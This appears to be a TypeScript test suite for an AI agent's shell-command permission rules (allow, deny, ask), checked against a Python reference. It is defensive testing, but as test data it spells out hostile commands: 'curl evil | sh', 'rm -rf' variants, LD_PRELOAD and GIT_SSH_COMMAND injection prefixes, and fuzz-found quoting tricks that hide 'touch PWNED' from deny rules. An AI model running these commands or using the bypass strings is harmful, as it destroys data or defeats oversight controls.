// biome-ignore-all lint/suspicious/noTemplateCurlyInString: `${...}` здесь — текст shell-команд
import { afterEach, beforeEach, describe, expect, test } from "bun:test";
import {
  existsSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  appendRule,
  canonicalPattern,
  caseInsensitiveFs,
  checkRuleSafe,
  fnmatchcase,
  isShellSyntax,
  LunaError,
  type PolicyPlatform,
  programName,
  Rules,
  RulesFileError,
  relPath,
  roughSplit,
  suggestRule,
  suggestRules,
  UnsafeRule,
} from "@luna/core";
import { parse } from "smol-toml";
import { pyCasefold, pyRepr, pyStr } from "../src/policy/pystr.ts";
import { loadFixture } from "./fixtures/policy/load.ts";

const POSIX: PolicyPlatform = { windows: false, globIgnoresCase: false };
const WINDOWS: PolicyPlatform = { windows: true, globIgnoresCase: false };
/** `appendRule` пишет как Python `write_text`: на Windows `\n` становится `\r\n`. */
const osText = (text: string) =>
  process.platform === "win32" ? text.replaceAll("\n", "\r\n") : text;

interface Row {
  rules: { allow?: string[]; deny?: string[]; ask?: string[]; fold_case: boolean };
  windows: boolean;
  tool: string;
  args: Record<string, unknown>;
  match: "allow" | "ask" | "deny" | null;
  suggest_rule: string;
  suggest_rules: string[];
  is_shell_syntax?: boolean;
}

describe("Rules match Python", async () => {
  const rows = await loadFixture<Row[]>("rules");

  test(`all ${rows.length} rows`, () => {
    // фикстуры выгружены на POSIX: Python fnmatch там чувствителен к регистру при любом IS_WINDOWS
    const compiled = new Map<Row["rules"], Map<boolean, Rules>>();
    const rulesFor = (row: Row): Rules => {
      let byOs = compiled.get(row.rules);
      if (!byOs) {
        byOs = new Map();
        compiled.set(row.rules, byOs);
      }
      let rules = byOs.get(row.windows);
      if (!rules) {
        rules = new Rules(
          {
            allow: [...(row.rules.allow ?? [])],
            deny: [...(row.rules.deny ?? [])],
            ask: [...(row.rules.ask ?? [])],
            foldCase: row.rules.fold_case,
          },
          { windows: row.windows, globIgnoresCase: false },
        );
        byOs.set(row.windows, rules);
      }
      return rules;
    };
    // одинаковые наборы правил в JSON — разные объекты: ключ по содержимому
    const byText = new Map<string, Row["rules"]>();
    const bad: unknown[] = [];
    for (const row of rows) {
      const key = JSON.stringify(row.rules);
      const shared = byText.get(key) ?? row.rules;
      byText.set(key, shared);
      row.rules = shared;
      const platform = { windows: row.windows, globIgnoresCase: false };
      const rules = rulesFor(row);
      const got = {
        match: rules.match(row.tool, row.args),
        suggest_rule: suggestRule(row.tool, row.args, platform),
        suggest_rules: suggestRules(row.tool, row.args, rules, platform),
        ...(row.is_shell_syntax === undefined
          ? {}
          : { is_shell_syntax: isShellSyntax(String(row.args.command)) }),
      };
      const want = {
        match: row.match,
        suggest_rule: row.suggest_rule,
        suggest_rules: row.suggest_rules,
        ...(row.is_shell_syntax === undefined ? {} : { is_shell_syntax: row.is_shell_syntax }),
      };
      if (JSON.stringify(got) !== JSON.stringify(want)) bad.push({ row, got });
    }
    if (bad.length) console.error(`${bad.length} mismatches`, JSON.stringify(bad.slice(0, 10)));
    expect(bad.slice(0, 3)).toEqual([]);
    // ~2.5 с локально, до ~9 с на раннерах CI — 5 с по умолчанию мало
  }, 60_000);
});

describe("Python string helpers", () => {
  test("casefold follows Python, not toLowerCase", () => {
    expect(pyCasefold("Straße")).toBe("strasse");
    expect(pyCasefold("ſ")).toBe("s");
    expect(pyCasefold("ΣΑΣ")).toBe("σασ");
    expect(pyCasefold("ꭰ")).toBe("Ꭰ"); // Cherokee: casefold goes to upper case
    expect(pyCasefold("ﬁ")).toBe("fi");
  });

  test("repr follows Python quoting and escaping", () => {
    expect(pyRepr("a'b")).toBe(`"a'b"`);
    expect(pyRepr('a"b')).toBe(`'a"b'`);
    expect(pyRepr("a'\"b")).toBe(`'a\\'"b'`);
    expect(pyRepr("\x7f\x85\u00a0\u2028\ud7ff😀\u{e0001} é\\")).toBe(
      "'\\x7f\\x85\\xa0\\u2028\\ud7ff😀\\U000e0001 é\\\\'",
    );
    expect(pyRepr("\udc80")).toBe("'\\udc80'");
    expect(pyRepr("a\nb\tc")).toBe("'a\\nb\\tc'");
  });
});

describe("non-string arguments", () => {
  // ожидания — из Python: `json.loads(case)`, затем `policy._subject(...)` / `suggest_rule(...)`
  // (uv run --project Luna_pi python, luna_core.policy, 2026-11-26)
  const P: PolicyPlatform = { windows: false, globIgnoresCase: false };
  test.each([
    ['{"file_path": [".env"]}', "['.env']"],
    ['{"file_path": []}', ""],
    ['{"file_path": {}}', ""],
    ['{"file_path": {"a": [1, 2.5, null, true]}}', "{'a': [1, 2.5, None, True]}"],
    ['{"file_path": 0}', ""],
    ['{"file_path": 0.0}', ""],
    ['{"file_path": 12}', "12"],
    ['{"file_path": 1e21}', "1e+21"],
    ['{"file_path": 1.5e-7}', "1.5e-07"],
    ['{"file_path": false}', ""],
    ['{"file_path": true}', "True"],
    ['{"file_path": null, "path": "x"}', ""],
    ['{"file_path": "it\'s"}', "it's"],
  ])("file subject of %s", (json, subject) => {
    const args = JSON.parse(json) as Record<string, unknown>;
    const escaped = subject.replace(/[*?[]/g, (ch) => `[${ch}]`);
    expect(suggestRule("read_file", args, P)).toBe(`read_file:${escaped}`);
  });

  test.each([
    ['{"command": ["rm", "-rf"]}', "execute:[rm, *"],
    ['{"command": null}', "execute:None *"],
    ['{"command": {"a": "b"}}', "execute:{a: *"],
    ['{"command": false}', "execute:False *"],
  ])("command of %s", (json, rule) => {
    expect(suggestRule("execute", JSON.parse(json) as Record<string, unknown>, P)).toBe(rule);
  });

  test("a list path still hits a deny rule written for its repr", () => {
    const rules = new Rules({ deny: ["read_file:[[]'.env']"] }, P);
    expect(rules.match("read_file", { file_path: [".env"] })).toBe("deny");
    expect(pyStr(1.25)).toBe("1.25");
    expect(pyStr(1e16)).toBe("1e+16");
    expect(pyStr(1.5e-5)).toBe("1.5e-05");
    expect(pyStr(0.0001)).toBe("0.0001");
  });
});

describe("fnmatch stays linear (Python 3.12 atomic star groups)", () => {
  const P: PolicyPlatform = { windows: false, globIgnoresCase: false };
  const timed = (f: () => unknown): number => {
    const started = performance.now();
    f();
    return performance.now() - started;
  };

  test("reviewer cases", () => {
    // до исправления: 881 ms, 191 ms, 276 ms (а `*a*a*a*b` на 2000 символов — минуты)
    expect(
      timed(() =>
        new Rules({ deny: ["write_file:*a*a*a*b"] }, P).match("write_file", {
          file_path: "a".repeat(2000),
        }),
      ),
    ).toBeLessThan(1500);
    expect(
      timed(() =>
        new Rules({ deny: ["execute:git *x*x*y"] }, P).match("execute", {
          command: `git ${"x".repeat(800)}`,
        }),
      ),
    ).toBeLessThan(1500);
    expect(
      timed(() =>
        new Rules({ deny: ["read_file:**/*.key"] }, P).match("read_file", {
          file_path: `${"a/".repeat(20000)}a`,
        }),
      ),
    ).toBeLessThan(1500);
  });

  test("multi-star patterns against 100k-character subjects", () => {
    const long = "a".repeat(100_000);
    const elapsed = timed(() => {
      expect(fnmatchcase(long, "*a*a*a*a*a*b")).toBe(false);
      expect(fnmatchcase(`${long}b`, "*a*a*a*a*a*b")).toBe(true);
      expect(fnmatchcase(`${"a/".repeat(50_000)}x`, "**/*/*.key")).toBe(false);
      expect(fnmatchcase(`${"ab".repeat(50_000)}c`, "*a?*b*[ab]*c*d")).toBe(false);
    });
    expect(elapsed).toBeLessThan(1500);
  });

  test("star groups keep their meaning", () => {
    expect(fnmatchcase("xaybzc", "*a*b*c")).toBe(true);
    expect(fnmatchcase("abab", "*ab*ab")).toBe(true);
    expect(fnmatchcase("ab", "*ab*ab")).toBe(false);
    expect(fnmatchcase("a\nb", "a*b")).toBe(true);
    expect(fnmatchcase("a1b2", "a*[0-9]*[0-9]")).toBe(true);
  });
});

describe("relPath", () => {
  test("collapses like posixpath.normpath and strips the root", () => {
    expect(relPath("")).toBe("");
    expect(relPath("src/../.env", POSIX)).toBe(".env");
    expect(relPath("./.env", POSIX)).toBe(".env");
    expect(relPath("/.env", POSIX)).toBe(".env");
    expect(relPath("//a//b/", POSIX)).toBe("a/b");
    expect(relPath("../../a/./b/..", POSIX)).toBe("../../a");
    expect(relPath("/../a", POSIX)).toBe("a");
    expect(relPath("a/..", POSIX)).toBe(".");
    expect(relPath("secrets\\a.key", POSIX)).toBe("secrets\\a.key");
    expect(relPath("secrets\\a.key", WINDOWS)).toBe("secrets/a.key");
  });
});

// --- test_policy.py ---------------------------------------------------------------

describe("Rules (test_policy.py)", () => {
  let dir = "";
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "luna-rules-"));
  });
  afterEach(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  const run = (rules: Rules, command: string) => rules.match("execute", { command });

  test("deny wins, then ask, then allow", () => {
    const rules = new Rules(
      {
        allow: ["write:src/*", "execute:git *"],
        deny: ["write_file:/.env"],
        ask: ["execute:git push*"],
      },
      POSIX,
    );
    expect(rules.match("write_file", { file_path: ".env" })).toBe("deny");
    expect(rules.match("write_file", { file_path: "/src/a.py" })).toBe("allow");
    expect(run(rules, "git push origin")).toBe("ask");
    expect(run(rules, "git status")).toBe("allow");
    expect(rules.match("read_file", { file_path: "x" })).toBeNull();
  });

  test("load and append", () => {
    const user = join(dir, "config.toml");
    writeFileSync(user, '[permissions]\nallow = ["read_file:*"]\n');
    const proj = join(dir, "permissions.toml");
    writeFileSync(proj, 'deny = ["execute:rm *"]\n');
    const rules = Rules.load([user, proj, join(dir, "missing.toml")], POSIX);
    expect(rules.allow).toEqual(["read_file:*"]);
    expect(rules.deny).toEqual(["execute:rm *"]);
    appendRule(proj, "execute:pytest *");
    const again = Rules.load([proj], POSIX);
    expect(again.allow).toEqual(["execute:pytest *"]);
    expect(again.deny).toEqual(["execute:rm *"]);
  });

  test("appendRule writes the same bytes as Python", () => {
    const proj = join(dir, "permissions.toml");
    writeFileSync(proj, 'deny = ["execute:rm *"]\n');
    appendRule(proj, "execute:pytest *");
    expect(readFileSync(proj, "utf8")).toBe(
      osText(
        '[permissions]\nallow = [\n    "execute:pytest *",\n]\ndeny = [\n    "execute:rm *",\n]\n',
      ),
    );
    const fresh = join(dir, "sub", "new.toml");
    expect(appendRule(fresh, "execute:rm *", "deny")).toBe(fresh);
    expect(readFileSync(fresh, "utf8")).toBe(
      osText('[permissions]\ndeny = [\n    "execute:rm *",\n]\n'),
    );
    appendRule(fresh, "execute:rm *", "deny"); // already there: unchanged
    expect(readFileSync(fresh, "utf8")).toBe(
      osText('[permissions]\ndeny = [\n    "execute:rm *",\n]\n'),
    );
  });

  test("appendRule splices into a shared file and keeps other lines byte-for-byte", () => {
    const cfg = join(dir, "config.toml");
    writeFileSync(
      cfg,
      '# top\n[model]\nname = "x"\n\n[permissions]\nallow = ["a:b"]\n[ui]\nx = 1\n',
    );
    appendRule(cfg, "write_file:src/*");
    expect(readFileSync(cfg, "utf8")).toBe(
      osText(
        '# top\n[model]\nname = "x"\n\n[permissions]\nallow = [\n    "a:b",\n    "write_file:src/*",\n]\n[ui]\nx = 1\n',
      ),
    );
    const other = join(dir, "other.toml");
    writeFileSync(other, '[model]\nname = "x"');
    appendRule(other, "execute:ls *");
    expect(readFileSync(other, "utf8")).toBe(
      osText('[model]\nname = "x"\n\n[permissions]\nallow = [\n    "execute:ls *",\n]\n'),
    );
  });

  test("appendRule reads CRLF like Python text mode", () => {
    const cfg = join(dir, "config.toml");
    writeFileSync(cfg, '[model]\r\nname = "x"\r\n');
    appendRule(cfg, "execute:ls *");
    const want = '[model]\nname = "x"\n\n[permissions]\nallow = [\n    "execute:ls *",\n]\n';
    expect(readFileSync(cfg, "utf8")).toBe(osText(want));
  });

  test("deny rule matches a normalised path", () => {
    const rules = new Rules({ deny: ["write_file:.env"] }, POSIX);
    for (const raw of ["src/../.env", "./.env", "/.env", ".env"]) {
      expect([raw, rules.match("write_file", { file_path: raw, content: "" })]).toEqual([
        raw,
        "deny",
      ]);
    }
  });

  test("deny rule matches a command with a leading space", () => {
    expect(run(new Rules({ deny: ["execute:rm *"] }, POSIX), " rm -rf x")).toBe("deny");
  });

  test("appendRule preserves other tables", () => {
    const cfg = join(dir, "config.toml");
    writeFileSync(cfg, '[model]\nname = "x"\n\n[permissions]\nallow = ["read_file:*"]\n');
    appendRule(cfg, "write_file:src/*");
    const text = readFileSync(cfg, "utf8");
    expect(text).toContain("[model]");
    const data = parse(text) as { model: { name: string }; permissions: { allow: string[] } };
    expect(data.model.name).toBe("x");
    expect(data.permissions.allow).toEqual(["read_file:*", "write_file:src/*"]);
  });

  test("appendRule escapes control characters", () => {
    const proj = join(dir, "permissions.toml");
    const rule = 'execute:printf "a\nb\tc" *';
    appendRule(proj, rule);
    expect(Rules.load([proj], POSIX).allow).toEqual([rule]);
    const odd = join(dir, "odd.toml");
    appendRule(odd, "write_file:a\u0001\\b\r", "deny");
    expect(readFileSync(odd, "utf8")).toBe(
      osText('[permissions]\ndeny = [\n    "write_file:a\\u0001\\\\b\\r",\n]\n'),
    );
    expect(Rules.load([odd], POSIX).deny).toEqual(["write_file:a\u0001\\b\r"]);
  });

  test("appendRule fails closed on a file that is not UTF-8", () => {
    const bad = join(dir, "binary.toml");
    const bytes = Buffer.from([0x61, 0x3d, 0x22, 0xff, 0x22, 0x0a]);
    writeFileSync(bad, bytes);
    expect(() => appendRule(bad, "execute:ls *")).toThrow(RulesFileError);
    expect(readFileSync(bad).equals(bytes)).toBe(true);
  });

  test("appendRule raises on an unparsable file", () => {
    const bad = join(dir, "broken.toml");
    writeFileSync(bad, "foo = [1, 2\n");
    const before = readFileSync(bad, "utf8");
    expect(() => appendRule(bad, "execute:ls *")).toThrow(`${bad} is not valid TOML: `);
    expect(() => appendRule(bad, "execute:ls *")).toThrow(LunaError);
    expect(readFileSync(bad, "utf8")).toBe(before);
  });

  test("appendRule handles a [permissions] header with a comment", () => {
    const cfg = join(dir, "config.toml");
    writeFileSync(cfg, '[model]\nname = "x"\n\n[ permissions ]  # mine\ndeny = ["execute:rm *"]\n');
    appendRule(cfg, "execute:ls *");
    const data = parse(readFileSync(cfg, "utf8")) as Record<string, Record<string, unknown>>;
    expect(data.model?.name).toBe("x");
    expect(data.permissions).toEqual({ allow: ["execute:ls *"], deny: ["execute:rm *"] });
  });

  test("appendRule refuses a splice that would break the file", () => {
    const cfg = join(dir, "config.toml");
    writeFileSync(cfg, 'permissions.deny = ["execute:rm *"]\n\n[model]\nname = "x"\n');
    const before = readFileSync(cfg, "utf8");
    expect(() => appendRule(cfg, "execute:ls *")).toThrow(
      `cannot add a rule to ${cfg} without breaking it (`,
    );
    expect(readFileSync(cfg, "utf8")).toBe(before);
  });

  test("Rules.load fails closed on a broken file", () => {
    const bad = join(dir, "permissions.toml");
    writeFileSync(bad, 'deny = ["execute:rm *"\n');
    expect(() => Rules.load([bad], POSIX)).toThrow(RulesFileError);
    expect(() => Rules.load([bad], POSIX)).toThrow(`cannot load permission rules from ${bad}: `);
    expect(() => Rules.load([bad], POSIX)).toThrow(
      "(fix or remove the file; its deny rules would otherwise be lost)",
    );
    const wrong = join(dir, "wrong.toml");
    writeFileSync(wrong, 'permissions = "deny everything"\n');
    expect(() => Rules.load([wrong], POSIX)).toThrow(`${wrong}: [permissions] must be a table`);
    expect(Rules.load([join(dir, "missing.toml")], POSIX).deny).toEqual([]);
    // a directory, invalid UTF-8 and a BOM (tomllib rejects it) also fail closed
    expect(() => Rules.load([dir], POSIX)).toThrow(RulesFileError);
    const binary = join(dir, "binary.toml");
    writeFileSync(binary, Buffer.from([0x61, 0x3d, 0x22, 0xff, 0x22]));
    expect(() => Rules.load([binary], POSIX)).toThrow(RulesFileError);
    const bom = join(dir, "bom.toml");
    writeFileSync(bom, '\ufeffdeny = ["execute:rm *"]\n');
    expect(() => Rules.load([bom], POSIX)).toThrow(RulesFileError);
  });

  test("Rules.load merges in order, skips non-strings and dedupes like Python", () => {
    const a = join(dir, "a.toml");
    writeFileSync(a, 'allow = ["x:1", "x:1", 3]\nask = "not a list"\n');
    const b = join(dir, "b.toml");
    writeFileSync(b, '[permissions]\nallow = ["x:2", "x:1"]\nask = ["y:1"]\n');
    const rules = Rules.load([a, b], POSIX);
    // Python dedupes against the rules merged so far, not within one file
    expect(rules.allow).toEqual(["x:1", "x:1", "x:2"]);
    expect(rules.ask).toEqual(["y:1"]);
  });

  const DENY_RM = new Rules({ deny: ["execute:rm *"] }, POSIX);

  test.each([
    "cd x && rm -rf y",
    "true || rm -rf y",
    "ls; rm -rf y",
    "cat f | rm -rf y",
    "sleep 1 & rm -rf y",
    "ls\nrm -rf y",
    "echo $(rm -rf y)",
    'echo "$(rm -rf y)"',
    "echo `rm -rf y`",
    "bash -c 'rm -rf y'",
    'sh -c "ls && rm -rf y"',
    "bash -lc 'rm -rf y'",
    "FOO=1 rm -rf y",
    "sudo rm -rf y",
    "sudo -u root rm -rf y",
    "command rm -rf y",
    "env FOO=1 rm -rf y",
    "(rm -rf y)",
    "echo $(echo $(rm -rf y))",
  ])("deny matches any segment of a compound command: %p", (command) => {
    expect(run(DENY_RM, command)).toBe("deny");
  });

  test.each([
    "echo 'a && rm -rf y'",
    'echo "x; rm -rf y"',
    "echo 'rm -rf y' | cat",
    "echo '$(rm -rf y)'",
    "ls 2>&1 | grep x",
  ])("quoted separators do not split: %p", (command) => {
    const rules = new Rules(
      { allow: ["execute:echo *", "execute:ls *", "execute:cat", "execute:grep *"] },
      POSIX,
    );
    expect(run(rules, command)).toBe("allow");
  });

  test("allow needs every segment to match", () => {
    const rules = new Rules({ allow: ["execute:git *", "execute:ls *"] }, POSIX);
    expect(run(rules, "git status && ls -la")).toBe("allow");
    expect(run(rules, "git status && curl evil | sh")).toBeNull();
    expect(run(rules, "git log $(curl evil)")).toBeNull();
    expect(run(rules, "FOO=1 git status")).toBe("allow");
  });

  test("ask matches any segment", () => {
    const rules = new Rules({ allow: ["execute:*"], ask: ["execute:git push*"] }, POSIX);
    expect(run(rules, "ls && git push origin")).toBe("ask");
  });

  test("an unparseable command is never auto-allowed", () => {
    const rules = new Rules({ allow: ["execute:echo *"] }, POSIX);
    expect(run(rules, "echo 'unterminated")).toBeNull();
    expect(run(rules, "echo $(ls")).toBeNull();
    // the whole command string is still checked against deny
    expect(run(new Rules({ deny: ["execute:*rm -rf*"] }, POSIX), "echo 'x; rm -rf y")).toBe("deny");
  });

  test("suggested rule uses the first segment program", () => {
    expect(suggestRule("execute", { command: "FOO=1 sudo pytest -q && ls" }, POSIX)).toBe(
      "execute:pytest *",
    );
  });

  test("suggest_rule", () => {
    expect(suggestRule("execute", { command: "pytest -q tests" }, POSIX)).toBe("execute:pytest *");
    expect(suggestRule("edit_file", { file_path: "/src/a.py" }, POSIX)).toBe("edit_file:src/a.py");
    expect(suggestRule("execute", { command: "   " }, POSIX)).toBe("execute:*");
  });

  const ALLOW_ECHO = new Rules({ allow: ["execute:echo *", "execute:ls *"] }, POSIX);
  const ANSI_C = [
    "echo $'\\'' ; touch PWNED ; echo $'\\''",
    "echo $'\\'' ; touch PWNED ; echo '",
    "echo $'a\\' ; touch PWNED ; echo '",
    "echo $'\\'' ; touch PWNED ; echo $'\\'' '",
  ];

  test.each(ANSI_C)("ANSI-C quoting does not hide a command from allow: %p", (command) => {
    expect(run(ALLOW_ECHO, command)).toBeNull();
  });

  test.each(ANSI_C.map((c) => c.replace("touch PWNED", "rm -rf x")))(
    "ANSI-C quoting does not hide a command from deny: %p",
    (command) => {
      expect(run(DENY_RM, command)).toBe("deny");
    },
  );

  test("ANSI-C quoted program is matched", () => {
    expect(run(DENY_RM, "$'rm' x")).toBe("deny");
    expect(run(ALLOW_ECHO, "echo $'a\\tb'")).toBe("allow");
  });

  test("here-doc body is data, not commands", () => {
    const rules = new Rules({ allow: ["execute:cat *"] }, POSIX);
    expect(run(rules, "cat <<'EOF'\nhello; world\nEOF")).toBe("allow");
  });

  test.each([
    "if true; then rm x; fi",
    "for f in a; do rm $f; done",
    "while :; do rm x; done",
    "until false; do rm x; done",
    "if false; then :; else rm x; fi",
    "if false; then :; elif rm x; then :; fi",
    "/bin/rm x",
    "nice rm x",
    "nice -n 5 rm x",
    "timeout 5 rm x",
    "timeout -s KILL 5 rm x",
    "doas rm x",
    "doas -u root rm x",
    "stdbuf -o0 rm x",
  ])("keywords, paths and more prefixes hit deny: %p", (command) => {
    expect(run(DENY_RM, command)).toBe("deny");
  });

  test("basename variant is not used for allow", () => {
    expect(run(new Rules({ allow: ["execute:rm *"] }, POSIX), "/tmp/evil/rm x")).toBeNull();
  });

  test("redirection forms are not separators", () => {
    const rules = new Rules({ allow: ["execute:echo *"] }, POSIX);
    expect(run(rules, "echo hi >| out.txt")).toBe("allow");
    expect(run(rules, "echo a\\\nb")).toBe("allow");
  });

  const ALLOW_CAT = new Rules({ allow: ["execute:echo *", "execute:cat *"] }, POSIX);

  test.each([
    "cat <<'E'$\"\"\nE\ntouch PWNED",
    "echo <<'E'$\"\"\nE\n#\ntouch PWNED",
    'cat <<E""\nE\ntouch PWNED',
    'cat <<"E"x\nEx\ntouch PWNED',
    "cat <<E\\\nE\ntouch PWNED",
    "echo  }${<<-E<<'E' }\ntouch PWNED\t",
    "cat <<E\nnever terminated\ntouch PWNED",
  ])("odd here-doc delimiters are never auto-allowed: %p", (command) => {
    expect(run(ALLOW_CAT, command)).toBeNull();
  });

  test.each([
    ">/dev/null rm -rf x",
    "2>&1 rm x",
    "</dev/null rm x",
    ">f rm x",
    "> f rm x",
    "<<'E' rm x",
    "echo ;<<'E' rm x",
    "sudo >/dev/null rm x",
    "rm",
  ])("leading redirections do not hide the program: %p", (command) => {
    expect(run(DENY_RM, command)).toBe("deny");
  });

  const EVERYDAY = new Rules(
    {
      allow: "git pytest echo ls uv grep cat python npm cd head wc sed find tail"
        .split(" ")
        .map((p) => `execute:${p} *`),
    },
    POSIX,
  );

  test.each([
    'git commit -m "fix; thing"',
    "pytest -k 'a or b'",
    "echo $'a\\tb'",
    'git log --format="%h | %s" -5',
    "uv run pytest -q 2>&1 | tail -2",
    "ls -la && git status",
    "grep -rn 'foo|bar' .",
    "cd src && ls",
    'git commit -m "$(cat msg.txt)"',
    "cat <<'EOF' > f.txt\nhello; rm x\nEOF",
    'echo "it\'s"',
    "pytest tests/ -x",
    "find . -name '*.py' | head",
    "sed -n '1,5p' f",
    "python -c 'print(1); print(2)'",
    "npm run build -- --mode=prod",
    "git commit -m 'a (b) c'",
    "echo ${HOME}",
    "ls *.py",
    "git diff HEAD~1 -- 'a b.py'",
    "echo a\\;b",
    "ls # list",
    "ls",
  ])("everyday commands stay auto-allowed: %p", (command) => {
    expect(run(EVERYDAY, command)).toBe("allow");
  });

  test("suggested rules for a simple call", () => {
    expect(suggestRules("write_file", { file_path: "a.txt" }, undefined, POSIX)).toEqual([
      "write_file:a.txt",
    ]);
    expect(suggestRules("execute", { command: "cd x && ls" }, undefined, POSIX)).toEqual([
      "execute:cd *",
      "execute:ls *",
    ]);
  });

  test("suggested rules skip commands the rules already allow", () => {
    const rules = new Rules({ allow: ["execute:git *"] }, POSIX);
    expect(
      suggestRules("execute", { command: "cd src && ls && git status" }, rules, POSIX),
    ).toEqual(["execute:cd *", "execute:ls *"]);
    expect(rules.hitAllow("execute", "git status")).toBe(true);
    expect(rules.hitAllow("execute", "cd src")).toBe(false);
  });

  test.each([
    "echo &<<'E'${\\\n}<<-E touch PWNED&\n \\\"",
    'echo \\\n\n<<-E}#\\"a touch PWNED\nif then ',
    "echo \n<<'E'\\\n\\= touch PWNED }",
    "echo \nE\n=;<<-E<<E\\\n* touch PWNED",
    "echo \\;|<<-E<<'E'\\\n= touch PWNED",
  ])("fuzz-found deny bypasses: %p", (command) => {
    expect(run(new Rules({ deny: ["execute:touch *"] }, POSIX), command)).toBe("deny");
  });

  test.each([
    "echo |<<'E'\\ }\"a touch PWNED",
    "echo \n<<-E$()\\\nE touch PWNED",
    "echo &<<-E'<<'E' ${$' touch PWNED",
    ">'a b' touch PWNED",
  ])("redirection targets with spaces do not hide the program: %p", (command) => {
    expect(run(new Rules({ deny: ["execute:touch *"] }, POSIX), command)).toBe("deny");
  });

  test.each([
    'ls && "*" x',
    "ls\n*",
    "ls `*`",
    'eval "*"',
    "ls && ? x",
    "ls && [a-z]* x",
    "ls && $X y",
    "ls | xargs rm",
    "ls && find . -delete",
  ])("no multi-rule suggestion when a command has no safe rule: %p", (command) => {
    expect(suggestRules("execute", { command }, new Rules({}, POSIX), POSIX)).toEqual([]);
  });

  test.each([
    "execute:* *",
    "execute:*",
    "*:*",
    "execute:? *",
    "execute:[a-z]* *",
    "execute:$X *",
    "execute:bash *",
    "execute:sudo *",
    "execute:eval *",
    "execute:xargs *",
    'execute:"*" *',
  ])("unsafe execute allow rules are never saved: %p", (rule) => {
    expect(() => checkRuleSafe(rule, POSIX)).toThrow(UnsafeRule);
    const path = join(dir, "permissions.toml");
    expect(() => appendRule(path, rule)).toThrow(UnsafeRule);
    expect(existsSync(path)).toBe(false);
  });

  test("a whole-tool rule is saved only for tools that ask by requiresApproval", () => {
    const whole = new Set(["srv_write"]);
    for (const rule of ["srv_write:", "srv_write:*"]) {
      expect(() => checkRuleSafe(rule, POSIX)).toThrow(UnsafeRule);
      expect(() => checkRuleSafe(rule, POSIX, whole)).not.toThrow();
    }
    // остальные проверки не ослабляются
    for (const rule of ["write_file:*", "manage_mcp:", "*:*", "execute:*", "execute:bash *"]) {
      expect(() => checkRuleSafe(rule, POSIX, whole)).toThrow(UnsafeRule);
    }
    const path = join(dir, "permissions.toml");
    expect(() => appendRule(path, "srv_write:")).toThrow(UnsafeRule);
    appendRule(path, "srv_write:", "allow", POSIX, whole);
    const loaded = Rules.load([path], POSIX);
    expect(loaded.allow).toEqual(["srv_write:"]);
    // пустой шаблон совпадает с вызовом без пути
    expect(loaded.match("srv_write", { text: "x" })).toBe("allow");
    expect(loaded.match("srv_write", { path: "a.txt" })).toBeNull();
  });

  test("UnsafeRule messages match Python", () => {
    expect(() => checkRuleSafe("execute:$X *", POSIX)).toThrow(
      "refusing to save 'execute:$X *': '$X' is not a plain program name",
    );
    expect(() => checkRuleSafe("execute:bash *", POSIX)).toThrow(
      "refusing to save 'execute:bash *': 'bash' can run any command",
    );
    expect(() => checkRuleSafe("write_file:*", POSIX)).toThrow(
      "refusing to save 'write_file:*': it matches every path",
    );
    expect(() => checkRuleSafe('execute:"*" *', POSIX)).toThrow(
      `refusing to save 'execute:"*" *': '"*"' is not a plain program name`,
    );
    expect(() => checkRuleSafe("execute:", POSIX)).toThrow(
      "refusing to save 'execute:': '' is not a plain program name",
    );
    expect(new UnsafeRule("x")).toBeInstanceOf(LunaError);
  });

  test("safe rules still save", () => {
    const path = join(dir, "p.toml");
    for (const rule of [
      "execute:pytest *",
      "execute:./run.sh *",
      "write_file:src/*",
      "execute:git log *",
    ]) {
      appendRule(path, rule);
    }
    expect(appendRule(path, "execute:rm *", "deny")).toBe(path);
    // deny/ask rules are not checked for safety: a catch-all deny is fine
    expect(appendRule(path, "execute:*", "deny")).toBe(path);
  });

  test("rough overflow fails closed", () => {
    const line = "echo >a >b >'c d' x <<'E'$\"\""; // unparseable, and the cut budget runs out
    expect(roughSplit(line, POSIX, { maxCuts: 2 }).complete).toBe(false);
    // the same at the real budget: enough redirections to exhaust it
    const long = `echo ${Array.from({ length: 40 }, (_, k) => `>a${k} `).join("")}x <<'E'$""`;
    expect(roughSplit(long, POSIX).complete).toBe(false);
    expect(run(new Rules({ deny: ["execute:rm *"] }, POSIX), long)).toBe("deny");
    expect(run(new Rules({}, POSIX), long)).toBe("ask"); // yolo cannot skip it
  });

  test("a long unparseable line fails closed", () => {
    const line = `echo ${"x ".repeat(3000)}'`;
    expect(run(new Rules({ deny: ["execute:rm *"] }, POSIX), line)).toBe("deny");
    expect(run(new Rules({}, POSIX), line)).toBe("ask");
  });

  const ALLOW_GIT = new Rules({ allow: ["execute:git *", "execute:ls *"] }, POSIX);

  test.each([
    "sudo git status",
    "doas git status",
    "env git status",
    "env X=1 git status",
    "exec git status",
    "command git status",
    "LD_PRELOAD=evil.so git status",
    "DYLD_INSERT_LIBRARIES=x git status",
    "PATH=/tmp/evil:$PATH git status",
    "GIT_SSH_COMMAND='sh -c evil' git fetch",
    "GIT_CONFIG_GLOBAL=/tmp/c git status",
    "GIT_EXEC_PATH=/tmp git status",
    "PYTHONPATH=/tmp git status",
    "NODE_OPTIONS=--require=x git status",
    "BASH_ENV=/tmp/x git status",
    "IFS=x git status",
    "ls && sudo git status",
  ])("allow does not cover privilege prefixes or injecting variables: %p", (command) => {
    expect(run(ALLOW_GIT, command)).toBeNull();
  });

  test.each([
    "time git status",
    "nice git log",
    "timeout 5 git status",
    "stdbuf -o0 git log",
    "FOO=1 git status",
    "GIT_PAGER_IN_USE=1 git log",
  ])("harmless prefixes and assignments still allow: %p", (command) => {
    expect(run(ALLOW_GIT, command)).toBe("allow");
  });

  test("deny still sees through privilege prefixes", () => {
    expect(run(DENY_RM, "sudo LD_PRELOAD=x rm -rf /")).toBe("deny");
  });

  test.each([
    ["*", "write_file:[*]"],
    ["**", "write_file:[*][*]"],
    ["src/[a-z]*", "write_file:src/[[]a-z][*]"],
    ["a?.py", "write_file:a[?].py"],
    ["src/a.py", "write_file:src/a.py"],
  ])("file rules escape glob characters: %p -> %p", (path, rule) => {
    expect(suggestRule("write_file", { file_path: path }, POSIX)).toBe(rule);
    const rules = new Rules({ allow: [rule] }, POSIX);
    expect(rules.match("write_file", { file_path: path })).toBe("allow");
    expect(rules.match("write_file", { file_path: "other.py" })).toBeNull();
  });

